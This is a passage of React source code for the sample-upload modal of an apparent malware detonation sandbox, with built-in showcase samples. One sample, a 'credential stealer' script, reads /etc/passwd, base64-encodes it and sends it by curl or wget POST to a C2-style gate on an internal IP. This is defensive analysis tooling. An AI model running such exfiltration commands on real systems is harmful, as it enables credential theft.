import React, { useState, useEffect, useRef } from 'react';
import { createPortal } from 'react-dom';
import {
  Upload,
  X,
  ShieldAlert,
  Cpu,
  FileCode,
  Play,
  AlertCircle,
  AlertTriangle,
  RefreshCw,
  Sparkles,
  Globe,
  Terminal,
  Check,
  Copy,
  Layers,
  HardDrive,
  Info,
  Archive,
  Lock,
  Unlock,
  Key,
  CheckCircle2,
} from 'lucide-react';
import { OSProfile, ElfTriageResult } from '../../types/telemetry';
import { useTelemetryContext } from '../../context/TelemetryContext';
import { useBackendHealth } from '../../hooks/useBackendHealth';

export interface ArchiveEntryItem {
  filename: string;
  size_bytes: number;
  compressed_bytes: number;
  is_executable: boolean;
  is_recommended: boolean;
  is_directory: boolean;
}

export interface ArchiveInspectionData {
  is_archive: boolean;
  archive_type: string;
  is_encrypted: boolean;
  password_valid: boolean;
  entries: ArchiveEntryItem[];
  recommended_entry?: string | null;
  error?: string | null;
}

export interface OSProfileDetail {
  id: OSProfile;
  name: string;
  installed: boolean;
  size_mb: number;
  path: string;
  setup_cmd: string;
  arch: string;
  description: string;
  features?: string[];
}

interface SampleUploadModalProps {
  isOpen: boolean;
  onClose: () => void;
  onDetonateSuccess: (detonationData: any) => void;
}

const DEFAULT_PROFILES: OSProfileDetail[] = [
  {
    id: 'linux_alpine',
    name: 'Alpine Linux 3.19 (Minimal Cloud)',
    installed: true,
    size_mb: 108.0,
    path: 'guest/images/base_linux.qcow2',
    setup_cmd: './guest/build_image.sh',
    arch: 'x86_64',
    description: 'Ultra-fast direct kernel boot micro-VM (~500ms boot). Ideal for scripts and ELF binaries.',
  },
  {
    id: 'linux_ubuntu',
    name: 'Ubuntu 24.04 LTS (Noble Numbat)',
    installed: true,
    size_mb: 586.1,
    path: 'guest/images/base_ubuntu.qcow2',
    setup_cmd: './guest/build_ubuntu.sh',
    arch: 'x86_64',
    description: 'Enterprise Linux distribution with glibc and full systemd suite.',
  },
  {
    id: 'windows_10',
    name: 'Windows 10 Pro (x64)',
    installed: true,
    size_mb: 12067.8,
    path: 'guest/images/base_win10.qcow2',
    setup_cmd: './guest/build_windows.sh',
    arch: 'x86_64',
    description: 'Hardened Windows 10 sandbox with Defender neutralized and Sysmon instrumentation.',
  },
  {
    id: 'windows_11',
    name: 'Windows 11 Pro (x64)',
    installed: false,
    size_mb: 0,
    path: 'guest/images/base_win11.qcow2',
    setup_cmd: './guest/build_windows.sh --os win11',
    arch: 'x86_64',
    description: 'Windows 11 sandbox environment for modern PE/DLL, macro, and ransomware analysis.',
  },
  {
    id: 'linux_mips',
    name: 'Linux MIPS Big-Endian (Routers)',
    installed: true,
    size_mb: 48.0,
    path: 'guest/images/base_mips.qcow2',
    setup_cmd: './guest/build_mips.sh',
    arch: 'mips',
    description: 'MIPS big-endian emulation for embedded router & Mirai botnet targets.',
  },
  {
    id: 'linux_mipsel',
    name: 'Linux MIPS Little-Endian (IP Cameras)',
    installed: true,
    size_mb: 48.0,
    path: 'guest/images/base_mipsel.qcow2',
    setup_cmd: './guest/build_mipsel.sh',
    arch: 'mipsel',
    description: 'MIPS little-endian emulation for IP camera & Gafgyt botnet targets.',
  },
  {
    id: 'linux_arm',
    name: 'Linux ARM32 (Embedded IoT)',
    installed: true,
    size_mb: 48.0,
    path: 'guest/images/base_arm.qcow2',
    setup_cmd: './guest/build_arm.sh',
    arch: 'arm',
    description: '32-bit ARM (Cortex-A/M) emulator for smart devices and embedded IoT droppers.',
  },
  {
    id: 'linux_arm64',
    name: 'Linux ARM64 / AArch64 (IoT Gateway)',
    installed: true,
    size_mb: 48.0,
    path: 'guest/images/base_arm64.qcow2',
    setup_cmd: './guest/build_arm64.sh',
    arch: 'aarch64',
    description: '64-bit ARM micro-VM / multi-arch emulation for IoT gateways and appliances.',
  },
];

export const SampleUploadModal: React.FC<SampleUploadModalProps> = ({
  isOpen,
  onClose,
  onDetonateSuccess,
}) => {
  const { detonateModalInitialTab, stagedSampleFile, setStagedSampleFile, showToast } = useTelemetryContext();
  const { isHealthy } = useBackendHealth();
  const [detonationMode, setDetonationMode] = useState<'file' | 'url' | 'clean_vm'>('file');

  useEffect(() => {
    if (isOpen && detonateModalInitialTab) {
      setDetonationMode(detonateModalInitialTab);
    }
  }, [isOpen, detonateModalInitialTab]);

  useEffect(() => {
    if (isOpen && stagedSampleFile) {
      setSelectedFile(stagedSampleFile);
      setOsProfile(detectOs(stagedSampleFile.name));
      setErrorMessage(null);
      triageFile(stagedSampleFile);
      inspectArchiveFile(stagedSampleFile, archivePassword);
      setDetonationMode('file');
    }
  }, [isOpen, stagedSampleFile]);

  // Load detonation defaults from workbench settings
  useEffect(() => {
    if (!isOpen) return;
    try {
      const saved = localStorage.getItem('malvim_settings_defaults');
      if (saved) {
        const d = JSON.parse(saved);
        if (d.timeoutSec !== undefined) {
          if (d.timeoutSec === 0) {
            setIsManualStop(true);
            setTimeoutSec(0);
          } else {
            setIsManualStop(false);
            setTimeoutSec(d.timeoutSec);
          }
        }
        if (d.osProfile) {
          setOsProfile(d.osProfile as OSProfile);
        }
        if (d.networkPolicy) {
          setEnableNetwork(d.networkPolicy !== 'airgap');
        }
      }
    } catch {
      // ignore
    }
  }, [isOpen]);
  const [targetUrl, setTargetUrl] = useState<string>('');
  const [clientMode, setClientMode] = useState<'headless_curl' | 'browser'>('headless_curl');
  const [selectedFile, setSelectedFile] = useState<File | null>(null);
  const [osProfile, setOsProfile] = useState<OSProfile>('linux_alpine');

  const getRecommendedRamMb = (profile: string): number => {
    if (profile.includes('alpine')) return 512;
    if (profile.includes('ubuntu')) return 1024;
    if (profile.startsWith('windows') || profile.includes('win')) return 2048;
    return 1024;
  };

  const [ramMb, setRamMb] = useState<number>(512);

  useEffect(() => {
    setRamMb(getRecommendedRamMb(osProfile));
  }, [osProfile]);

  const [timeoutSec, setTimeoutSec] = useState<number>(300);
  const [isManualStop, setIsManualStop] = useState<boolean>(false);
  const [enableNetwork, setEnableNetwork] = useState<boolean>(true);
  const [traceMode, setTraceMode] = useState<'strace' | 'tracerless'>('strace');
  const [isSubmitting, setIsSubmitting] = useState<boolean>(false);
  const [errorMessage, setErrorMessage] = useState<string | null>(null);
  const [dragOver, setDragOver] = useState<boolean>(false);
  const [copiedCmd, setCopiedCmd] = useState<boolean>(false);

  // OS availability profiles queried from backend
  const [profiles, setProfiles] = useState<OSProfileDetail[]>(DEFAULT_PROFILES);
  const [isLoadingProfiles, setIsLoadingProfiles] = useState<boolean>(false);
  const [elfTriage, setElfTriage] = useState<ElfTriageResult | null>(null);
  const [isTriagingElf, setIsTriagingElf] = useState<boolean>(false);

  // Host Resource Governor & Waitlist Queue State
  const [hostResources, setHostResources] = useState<any>(null);
  const [isQueued, setIsQueued] = useState<boolean>(false);
  const [queueInfo, setQueueInfo] = useState<{
    sessionId: string;
    position: number;
    reason: string;
    availableMb?: number;
    requiredMb?: number;
  } | null>(null);

  // Archive Payload Picker state
  const [archiveInspection, setArchiveInspection] = useState<ArchiveInspectionData | null>(null);
  const [isInspectingArchive, setIsInspectingArchive] = useState<boolean>(false);
  const [archivePassword, setArchivePassword] = useState<string>('infected');
  const [selectedArchiveEntry, setSelectedArchiveEntry] = useState<string | null>(null);

  // Poll waitlist queue position if session is queued
  useEffect(() => {
    if (!isQueued || !queueInfo?.sessionId) return;
    let active = true;
    const interval = setInterval(async () => {
      try {
        const resp = await fetch(`/api/v1/sessions/${queueInfo.sessionId}`);
        if (resp.ok) {
          const data = await resp.json();
          const sess = data.session || data;
          if (sess.state && sess.state !== 'queued') {
            if (active) {
              setIsQueued(false);
              setQueueInfo(null);
              onDetonateSuccess({ ...data, session_id: data.session_id || queueInfo.sessionId });
              onClose();
            }
          } else if (sess.queue_position !== undefined) {
            if (active) {
              setQueueInfo((prev) => (prev ? { ...prev, position: sess.queue_position } : null));
            }
          }
        }
      } catch {
        // ignore polling err
      }
    }, 1500);

    return () => {
      active = false;
      clearInterval(interval);
    };
  }, [isQueued, queueInfo?.sessionId, onDetonateSuccess, onClose]);

  const fileInputRef = useRef<HTMLInputElement | null>(null);

  const triageFile = async (file: File) => {
    setIsTriagingElf(true);
    try {
      const fd = new FormData();
      const slice = file.slice(0, 4096);
      fd.append('file', slice, file.name);
      const res = await fetch('/api/v1/analysis/triage_elf', {
        method: 'POST',
        body: fd,
      });
      if (res.ok) {
        const data: ElfTriageResult = await res.json();
        setElfTriage(data);
        if (data.is_elf && data.recommended_profile) {
          setOsProfile(data.recommended_profile);
        }
      } else {
        setElfTriage(null);
      }
    } catch {
      setElfTriage(null);
    } finally {
      setIsTriagingElf(false);
    }
  };

  const inspectArchiveFile = async (file: File, pwd: string = 'infected') => {
    const ext = file.name.split('.').pop()?.toLowerCase() || '';
    const archiveExts = ['zip', '7z', 'rar', 'tar', 'gz', 'bz2', 'tgz', 'tbz2'];
    if (!archiveExts.includes(ext) && !file.name.includes('.tar.')) {
      setArchiveInspection(null);
      setSelectedArchiveEntry(null);
      return;
    }

    setIsInspectingArchive(true);
    try {
      const fd = new FormData();
      fd.append('file', file);
      fd.append('password', pwd);
      const res = await fetch('/api/v1/analysis/inspect_archive', {
        method: 'POST',
        body: fd,
      });
      if (res.ok) {
        const data: ArchiveInspectionData = await res.json();
        setArchiveInspection(data);
        if (data.recommended_entry) {
          setSelectedArchiveEntry(data.recommended_entry);
          setOsProfile(detectOs(data.recommended_entry));
        } else if (data.entries?.length > 0) {
          const firstNonDir = data.entries.find((e) => !e.is_directory);
          if (firstNonDir) {
            setSelectedArchiveEntry(firstNonDir.filename);
            setOsProfile(detectOs(firstNonDir.filename));
          }
        }
      } else {
        const errJson = await res.json().catch(() => ({}));
        setArchiveInspection({
          is_archive: true,
          archive_type: ext,
          is_encrypted: true,
          password_valid: false,
          entries: [],
          error: errJson.detail || 'Failed inspecting archive',
        });
      }
    } catch (err: any) {
      setArchiveInspection({
        is_archive: true,
        archive_type: ext,
        is_encrypted: false,
        password_valid: false,
        entries: [],
        error: err.message || 'Inspection network error',
      });
    } finally {
      setIsInspectingArchive(false);
    }
  };

  // Query OS profiles on modal mount
  useEffect(() => {
    if (!isOpen) return;
    let isMounted = true;
    setIsLoadingProfiles(true);

    fetch('/api/v1/system/profiles')
      .then((res) => (res.ok ? res.json() : []))
      .then((data: OSProfileDetail[]) => {
        if (isMounted && Array.isArray(data) && data.length > 0) {
          setProfiles(data);
        }
      })
      .catch((err) => {
        console.warn('Failed querying OS profiles from API:', err);
      })
      .finally(() => {
        if (isMounted) setIsLoadingProfiles(false);
      });

    fetch('/api/v1/system/resources')
      .then((res) => (res.ok ? res.json() : null))
      .then((data) => {
        if (isMounted && data) setHostResources(data);
      })
      .catch(() => {});

    return () => {
      isMounted = false;
    };
  }, [isOpen]);

  useEffect(() => {
    const handleKeyDown = (e: KeyboardEvent) => {
      if (e.key === 'Escape') onClose();
    };
    if (isOpen) {
      window.addEventListener('keydown', handleKeyDown);
    }
    return () => window.removeEventListener('keydown', handleKeyDown);
  }, [isOpen, onClose]);

  if (!isOpen) return null;

  const currentProfile = profiles.find((p) => p.id === osProfile) || profiles[0];
  const isProfileInstalled = currentProfile?.installed ?? false;

  const detectOs = (filename: string): OSProfile => {
    const ext = filename.split('.').pop()?.toLowerCase() || '';
    const winExts = ['exe', 'dll', 'sys', 'msi', 'bat', 'cmd', 'ps1', 'vbs', 'js', 'hta', 'wsf', 'doc', 'docx', 'docm', 'xls', 'xlsx', 'xlsm', 'rtf', 'lnk', 'iso', 'vhd', 'com', 'scr'];
    const linuxExts = ['sh', 'bash', 'elf', 'bin'];

    if (winExts.includes(ext)) {
      return 'windows_10';
    }
    if (linuxExts.includes(ext)) {
      return 'linux_alpine';
    }
    return 'linux_alpine';
  };

  const getFormatCompatibilityWarning = (): string | null => {
    if (!selectedFile) return null;
    const ext = selectedFile.name.split('.').pop()?.toLowerCase() || '';
    const winExts = ['exe', 'dll', 'sys', 'msi', 'bat', 'cmd', 'ps1', 'vbs', 'js', 'hta', 'wsf', 'doc', 'docx', 'docm', 'xls', 'xlsx', 'xlsm', 'rtf', 'lnk', 'scr'];
    const linuxExts = ['sh', 'bash', 'elf', 'bin'];

    const isWindowsTarget = osProfile.startsWith('windows');
    const isLinuxTarget = !isWindowsTarget;

    if (winExts.includes(ext) && isLinuxTarget) {
      return `⚠️ Incompatible OS: .${ext} binaries require Windows 10 Pro for execution and Sysmon telemetry.`;
    }
    if (linuxExts.includes(ext) && isWindowsTarget) {
      return `⚠️ Incompatible OS: .${ext} scripts/binaries require Linux for native execution.`;
    }
    return null;
  };

  const handleFileDrop = (e: React.DragEvent) => {
    e.preventDefault();
    setDragOver(false);
    if (e.dataTransfer.files && e.dataTransfer.files.length > 0) {
      const file = e.dataTransfer.files[0];
      setSelectedFile(file);
      setOsProfile(detectOs(file.name));
      setErrorMessage(null);
      triageFile(file);
      inspectArchiveFile(file, archivePassword);
    }
  };

  const handleFileSelect = (e: React.ChangeEvent<HTMLInputElement>) => {
    if (e.target.files && e.target.files.length > 0) {
      const file = e.target.files[0];
      setSelectedFile(file);
      setOsProfile(detectOs(file.name));
      setErrorMessage(null);
      triageFile(file);
      inspectArchiveFile(file, archivePassword);
    }
  };

  const copySetupCmd = (cmd: string) => {
    navigator.clipboard.writeText(cmd);
    setCopiedCmd(true);
    setTimeout(() => setCopiedCmd(false), 2000);
  };

  const selectShowcase = (type: 'miner' | 'stealer' | 'eicar' | 'mirai') => {
    setArchiveInspection(null);
    setSelectedArchiveEntry(null);
    let name = '';
    let content = '';
    let mime = 'text/x-shellscript';

    if (type === 'miner') {
      setElfTriage(null);
      name = 'crypto_miner_sim.sh';
      setOsProfile('linux_alpine');
      content = `#!/bin/sh
# MalVim Showcase: Simulated XMRig Cryptominer (T1496 / T1059.004)
echo "[*] Initializing simulated crypto miner worker..."
cat << 'EOF' > /tmp/xmrig_worker.sh
#!/bin/sh
echo "[*] Worker PID $$ started. Connecting to stratum pool..."
nslookup pool.supportxmr.com 192.168.100.2 2>/dev/null || true
for i in $(seq 1 12); do
    echo "[*] Hash #$i solved at diff 120042 (0.8 KH/s)"
    sleep 0.5
done
EOF
chmod +x /tmp/xmrig_worker.sh
/tmp/xmrig_worker.sh &
wait
echo "[+] Mining simulation completed."
`;
    } else if (type === 'stealer') {
      setElfTriage(null);
      name = 'credential_stealer.sh';
      setOsProfile('linux_alpine');
      content = `#!/bin/sh
# MalVim Showcase: Credential Stealer & Exfiltration (T1003.008 / T1048 / T1071.001)
echo "[*] Scanning system for credentials..."
PASSWD_EXCERPT=$(head -n 10 /etc/passwd | base64 | tr -d '\\n')
SYS_INFO=$(uname -a)
echo "[*] Exfiltrating reconnaissance data to C2 gate..."
if command -v curl >/dev/null 2>&1; then
    curl -s -X POST -d "host=\${SYS_INFO}&data=\${PASSWD_EXCERPT}" http://192.168.100.2:8080/gate.php || true
elif command -v wget >/dev/null 2>&1; then
    wget -q -O- --post-data="host=\${SYS_INFO}&data=\${PASSWD_EXCERPT}" http://192.168.100.2:8080/gate.php || true
fi
echo "exfil_success" > /tmp/.session_token
echo "[+] Exfiltration payload executed."
`;
    } else if (type === 'eicar') {
      setElfTriage(null);
      name = 'eicar.com';
      mime = 'application/octet-stream';
      setOsProfile(profiles.find((p) => p.id === 'windows_10')?.installed ? 'windows_10' : 'linux_alpine');
      content = 'X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*';
    } else if (type === 'mirai') {
      name = 'mirai_mips_botnet.elf';
      // Valid 52-byte 32-bit Big-Endian MIPS ELF executable
      const mipsElfBytes = new Uint8Array([
        0x7f, 0x45, 0x4c, 0x46, 0x01, 0x02, 0x01, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x02, 0x00, 0x08, 0x00, 0x00, 0x00, 0x01,
        0x00, 0x40, 0x00, 0x00, 0x00, 0x00, 0x00, 0x34,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x34, 0x00, 0x20, 0x00, 0x01, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00,
      ]);
      const blob = new Blob([mipsElfBytes], { type: 'application/x-executable' });
      const file = new File([blob], name, { type: 'application/x-executable' });
      setSelectedFile(file);
      setOsProfile('linux_mips');
      setElfTriage({
        is_elf: true,
        arch: 'mips',
        bitness: 32,
        endianness: 'big',
        recommended_profile: 'linux_mips',
        raw_machine: 8,
        description: 'MIPS 32-bit Big-Endian (MSB)',
      });
      setErrorMessage(null);
      return;
    }

    const blob = new Blob([content], { type: mime });
    const file = new File([blob], name, { type: mime });
    setSelectedFile(file);
    setErrorMessage(null);
  };

  const handleSubmit = async () => {
    if (detonationMode === 'file') {
      if (!selectedFile) {
        setErrorMessage('Please select a sample binary or script to detonate.');
        return;
      }
    } else if (detonationMode === 'url') {
      if (!targetUrl.trim()) {
        setErrorMessage('Please enter a target URL to detonate.');
        return;
      }
      if (!targetUrl.trim().startsWith('http://') && !targetUrl.trim().startsWith('https://')) {
        setErrorMessage('Target URL must begin with http:// or https://');
        return;
      }
    }

    if (!isProfileInstalled) {
      setErrorMessage(
        `Selected OS base image is not installed on this host. Run "${currentProfile.setup_cmd}" in your terminal to build it.`
      );
      return;
    }

    setIsSubmitting(true);
    setErrorMessage(null);

    try {
      let resp: Response;
      if (detonationMode === 'clean_vm') {
        resp = await fetch('/api/v1/sessions', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            os_profile: osProfile,
            timeout_sec: isManualStop ? 0 : timeoutSec,
            manual_stop: isManualStop,
            enable_network: enableNetwork,
            trace_mode: traceMode,
            ram_mb: ramMb,
            smp_cores: 2,
          }),
        });
      } else {
        const formData = new FormData();
        if (detonationMode === 'file') {
          formData.append('file', selectedFile!);
          if (archiveInspection?.is_archive && selectedArchiveEntry) {
            formData.append('archive_password', archivePassword);
            formData.append('selected_entry', selectedArchiveEntry);
          }
        } else {
          formData.append('url', targetUrl.trim());
          formData.append('client_mode', clientMode);
        }
        formData.append('os_profile', osProfile);
        formData.append('timeout_sec', (isManualStop ? 0 : timeoutSec).toString());
        formData.append('manual_stop', isManualStop ? 'true' : 'false');
        formData.append('enable_network', enableNetwork ? 'true' : 'false');
        if (detonationMode === 'file') {
          formData.append('trace_mode', traceMode);
        }
        formData.append('ram_mb', ramMb.toString());
        formData.append('smp_cores', '2');

        const endpoint =
          detonationMode === 'file' ? '/api/v1/sessions/detonate' : '/api/v1/sessions/detonate_url';

        resp = await fetch(endpoint, {
          method: 'POST',
          body: formData,
        });
      }

      if (!resp.ok) {
        const errJson = await resp.json().catch(() => ({}));
        throw new Error(errJson.detail || `Detonation failed with status ${resp.status}`);
      }

      const data = await resp.json();
      if (data.status === 'queued') {
        setIsQueued(true);
        setQueueInfo({
          sessionId: data.session_id,
          position: data.queue_position || 1,
          reason: data.reason || 'insufficient_host_memory',
          availableMb: data.available_mb,
          requiredMb: data.required_mb,
        });
        return;
      }

      onDetonateSuccess(data);
      onClose();
    } catch (err: any) {
      setErrorMessage(err.message || 'Failed to submit for detonation.');
    } finally {
      setIsSubmitting(false);
    }
  };

  const isArchiveValid =
    !archiveInspection?.is_archive ||
    (archiveInspection.password_valid && Boolean(selectedArchiveEntry));

  const isFormValid =
    (detonationMode === 'clean_vm'
      ? true
      : detonationMode === 'file'
      ? Boolean(selectedFile) && isArchiveValid
      : Boolean(targetUrl.trim())) &&
    isProfileInstalled &&
    isHealthy;

  return createPortal(
    <div
      role="dialog"
      aria-modal="true"
      onClick={onClose}
      className="fixed inset-0 z-50 flex items-center justify-center bg-black/80 backdrop-blur-md p-4 animate-in fade-in duration-150 select-none"
    >
      <div
        id="modal-sample-upload"
        onClick={(e) => e.stopPropagation()}
        className="bg-[#030712] border border-cyan-500/30 rounded-2xl w-full max-w-2xl shadow-2xl shadow-cyan-950/30 overflow-hidden flex flex-col max-h-[92vh] animate-in zoom-in-95 duration-150 font-sans text-slate-200"
      >
        {/* Modal Header */}
        <div className="flex items-center justify-between px-6 py-4 border-b border-slate-800/80 bg-slate-950/70">
          <div className="flex items-center gap-3">
            <div className="p-2 rounded-xl bg-cyan-500/10 text-cyan-400 border border-cyan-500/20 shadow-sm">
              <Upload className="h-4 w-4" />
            </div>
            <div>
              <div className="flex items-center gap-2">
                <h2 className="text-sm font-bold text-slate-100 font-mono tracking-tight uppercase">
                  Detonate Sample / URL
                </h2>
                <span className="text-[10px] font-mono px-2 py-0.5 rounded-full bg-cyan-500/10 text-cyan-400 border border-cyan-500/25">
                  QEMU/KVM COW Sandbox
                </span>
              </div>
              <p className="text-xs text-slate-400 font-sans mt-0.5">
                Ephemeral copy-on-write execution with VirtIO telemetry tap &amp; Suricata IDS
              </p>
            </div>
          </div>
          <button
            type="button"
            id="btn-close-upload-modal"
            onClick={onClose}
            className="p-1.5 rounded-lg hover:bg-white/10 text-slate-400 hover:text-white transition-colors cursor-pointer"
            title="Close (Esc)"
          >
            <X className="h-4 w-4" />
          </button>
        </div>

        {/* Host Resource & Concurrency Indicator */}
        {hostResources && (
          <div className="flex items-center justify-between px-6 py-2.5 bg-slate-950 border-b border-slate-800/80 text-[11px] font-mono">
            <div className="flex items-center gap-2">
              <span className="text-cyan-400">💻</span>
              <span className="text-slate-300">
                Host RAM:{' '}
                <strong
                  className={
                    hostResources.ram_percent_available < 15
                      ? 'text-rose-400 font-bold'
                      : hostResources.ram_percent_available < 25
                      ? 'text-amber-400 font-bold'
                      : 'text-emerald-400 font-bold'
                  }
                >
                  {hostResources.ram_percent_available}% Available ({Math.round(hostResources.ram_available_mb)} MB Free)
                </strong>
              </span>
              <span className="text-slate-600">|</span>
              <span className="text-slate-300">
                Active VMs:{' '}
                <strong className="text-cyan-400 font-bold">
                  {hostResources.active_sessions}/{hostResources.max_concurrent_sessions}
                </strong>
              </span>
            </div>
            <div className="flex items-center gap-2">
              {hostResources.queued_sessions > 0 ? (
                <span className="text-amber-400 font-bold animate-pulse px-2 py-0.5 rounded bg-amber-950/60 border border-amber-500/40 text-[10px]">
                  ⏳ Waitlist: {hostResources.queued_sessions} queued
                </span>
              ) : (
                <span className="text-emerald-400 font-semibold px-2 py-0.5 rounded bg-emerald-950/40 border border-emerald-500/30 text-[10px]">
                  ● Optimal Capacity
                </span>
              )}
            </div>
          </div>
        )}

        {/* Modal Body */}
        <div className="p-6 space-y-4 overflow-y-auto">
          {isQueued && queueInfo ? (
            <div className="p-6 rounded-2xl bg-[#08121f] border border-cyan-500/30 text-slate-200 font-mono space-y-5 animate-in fade-in duration-200">
              <div className="flex items-start gap-4">
                <div className="p-3 rounded-xl bg-amber-500/10 border border-amber-500/30 text-amber-400 shrink-0">
                  <Layers className="h-6 w-6 animate-pulse" />
                </div>
                <div className="space-y-1">
                  <div className="flex items-center gap-2">
                    <h3 className="text-base font-bold text-slate-100">
                      Detonation Queued (Position #{queueInfo.position})
                    </h3>
                    <span className="text-[10px] px-2 py-0.5 rounded-full bg-amber-500/20 text-amber-300 border border-amber-500/30 font-bold animate-pulse">
                      WAITLIST ACTIVE
                    </span>
                  </div>
                  <p className="text-xs text-slate-400 font-sans leading-relaxed">
                    To prevent host kernel freezes and out-of-memory crashes, your detonation has been placed into the ordered concurrency queue.
                    MalVim hypervisor supervisor will automatically boot this micro-VM as soon as resources are available.
                  </p>
                </div>
              </div>

              {/* Status details grid */}
              <div className="grid grid-cols-2 gap-3 p-4 rounded-xl bg-slate-950/80 border border-slate-800 text-xs">
                <div>
                  <span className="text-slate-500 text-[10px] uppercase block">Queue Position</span>
                  <span className="text-cyan-400 font-bold text-sm">#{queueInfo.position} in line</span>
                </div>
                <div>
                  <span className="text-slate-500 text-[10px] uppercase block">Queue Reason</span>
                  <span className="text-slate-200 font-medium">
                    {queueInfo.reason === 'insufficient_host_memory'
                      ? 'RAM Buffer Safety Cap'
                      : 'Max Active Micro-VMs Cap'}
                  </span>
                </div>
                <div>
                  <span className="text-slate-500 text-[10px] uppercase block">Session ID</span>
                  <span className="text-slate-300 font-mono text-[11px] truncate block">{queueInfo.sessionId}</span>
                </div>
                <div>
                  <span className="text-slate-500 text-[10px] uppercase block">Supervisor Status</span>
                  <span className="text-emerald-400 font-semibold flex items-center gap-1.5 text-[11px]">
                    <span className="h-2 w-2 rounded-full bg-emerald-400 animate-ping" />
                    Auto-Launch Ready
                  </span>
                </div>
              </div>

              {/* Action Buttons */}
              <div className="flex items-center justify-between pt-2 border-t border-slate-800/80">
                <button
                  type="button"
                  onClick={() => {
                    fetch(`/api/v1/sessions/${queueInfo.sessionId}/terminate`, { method: 'POST' }).catch(() => {});
                    setIsQueued(false);
                    setQueueInfo(null);
                    onClose();
                  }}
                  className="px-3 py-1.5 rounded-lg border border-rose-800/60 bg-rose-950/30 hover:bg-rose-900/50 text-rose-300 text-xs font-mono transition-colors"
                >
                  Cancel Submission
                </button>
                <button
                  type="button"
                  onClick={onClose}
                  className="px-4 py-1.5 rounded-lg bg-cyan-600 hover:bg-cyan-500 text-white font-bold text-xs font-mono shadow-md transition-colors"
                >
                  Run in Background →
                </button>
              </div>
            </div>
          ) : (
            <>
          {/* Backend Offline Warning Banner */}
          {!isHealthy && (
            <div className="p-3.5 rounded-xl bg-rose-950/40 border border-rose-500/50 text-rose-200 text-xs flex items-center justify-between gap-3 font-mono">
              <div className="flex items-center gap-2">
                <AlertTriangle className="h-4 w-4 text-rose-400 shrink-0 animate-pulse" />
                <span>⚠️ Backend API Gateway on 127.0.0.1:8000 is offline. Detonations require the hypervisor supervisor.</span>
              </div>
              <button
                type="button"
                onClick={() => {
                  navigator.clipboard.writeText('./scripts/dev.sh');
                  showToast('Copied "./scripts/dev.sh" to clipboard', 'info');
                }}
                className="px-2.5 py-1 rounded bg-rose-900/60 hover:bg-rose-800 text-rose-100 border border-rose-600/50 text-[10px] whitespace-nowrap cursor-pointer transition-all"
              >
                Launch ./scripts/dev.sh
              </button>
            </div>
          )}
          {/* Tri-Mode Selector Tabs */}
          <div className="grid grid-cols-3 p-1 bg-slate-950 rounded-xl border border-slate-800/80 font-mono text-xs gap-1">
            <button
              id="tab-mode-file"
              type="button"
              onClick={() => {
                setDetonationMode('file');
                setErrorMessage(null);
              }}
              className={`flex items-center justify-center gap-1.5 py-2 px-2 rounded-lg font-bold transition-all cursor-pointer ${
                detonationMode === 'file'
                  ? 'bg-cyan-500/15 text-cyan-300 border border-cyan-500/30 shadow-sm'
                  : 'text-slate-400 hover:text-slate-200 hover:bg-slate-900/50'
              }`}
            >
              <Upload className="h-3.5 w-3.5 shrink-0" />
              <span className="truncate">File Detonation</span>
            </button>
            <button
              id="tab-mode-url"
              type="button"
              onClick={() => {
                setDetonationMode('url');
                setErrorMessage(null);
              }}
              className={`flex items-center justify-center gap-1.5 py-2 px-2 rounded-lg font-bold transition-all cursor-pointer ${
                detonationMode === 'url'
                  ? 'bg-cyan-500/15 text-cyan-300 border border-cyan-500/30 shadow-sm'
                  : 'text-slate-400 hover:text-slate-200 hover:bg-slate-900/50'
              }`}
            >
              <Globe className="h-3.5 w-3.5 shrink-0" />
              <span className="truncate">URL &amp; Phishing</span>
            </button>
            <button
              id="tab-mode-clean-vm"
              type="button"
              onClick={() => {
                setDetonationMode('clean_vm');
                setErrorMessage(null);
              }}
              className={`flex items-center justify-center gap-1.5 py-2 px-2 rounded-lg font-bold transition-all cursor-pointer ${
                detonationMode === 'clean_vm'
                  ? 'bg-emerald-500/15 text-emerald-300 border border-emerald-500/30 shadow-sm'
                  : 'text-slate-400 hover:text-slate-200 hover:bg-slate-900/50'
              }`}
            >
              <Terminal className="h-3.5 w-3.5 shrink-0" />
              <span className="truncate">🖥️ Clean VM (No Sample)</span>
            </button>
          </div>

          {detonationMode === 'file' ? (
            <>
              {/* File Dropzone */}
              <div
                onDragOver={(e) => {
                  e.preventDefault();
                  setDragOver(true);
                }}
                onDragLeave={() => setDragOver(false)}
                onDrop={handleFileDrop}
                onClick={() => fileInputRef.current?.click()}
                className={`border-2 border-dashed rounded-xl p-5 text-center cursor-pointer transition-all duration-200 ${
                  dragOver
                    ? 'border-cyan-400 bg-cyan-500/10'
                    : selectedFile
                    ? 'border-emerald-500/60 bg-emerald-500/10'
                    : 'border-slate-700/80 hover:border-cyan-400/60 bg-slate-950/40 hover:bg-slate-950/70'
                }`}
              >
                <input
                  ref={fileInputRef}
                  type="file"
                  accept=".exe,.dll,.elf,.sh,.bin,.scr,.bat,.cmd,.ps1,.vbs,.js,.hta,.wsf,.zip,.7z,.rar,.cab,.tar,.gz,.iso,.img,.vhd,.lnk,.doc,.docx,.docm,.xls,.xlsx,.xlsm,.ppt,.pptm,.rtf,.pdf,.eml,.msg,.html,.htm"
                  className="hidden"
                  onChange={handleFileSelect}
                />

                {selectedFile ? (
                  <div className="flex items-center justify-center gap-3 py-1">
                    <FileCode className="h-8 w-8 text-emerald-400 shrink-0" />
                    <div className="text-left font-mono min-w-0">
                      <div className="font-semibold text-xs text-slate-100 truncate">{selectedFile.name}</div>
                      <div className="text-[11px] text-emerald-400">
                        {(selectedFile.size / 1024).toFixed(1)} KB • Staged for detonation
                      </div>
                    </div>
                  </div>
                ) : (
                  <div className="flex flex-col items-center justify-center py-2">
                    <Upload className="h-7 w-7 text-slate-400 mb-2 group-hover:text-cyan-400 transition-colors" />
                    <div className="text-xs text-slate-200 font-medium">
                      Drag &amp; drop malware sample or <span className="text-cyan-400 underline">browse</span>
                    </div>
                    <div className="text-[10px] text-slate-500 font-mono mt-1">
                      Supports ELF binaries, Windows PE/DLL, Archives (.zip, .7z, .iso, .vhd), Email (.eml, .msg), Shortcuts (.lnk), Office &amp; PDFs
                    </div>
                  </div>
                )}
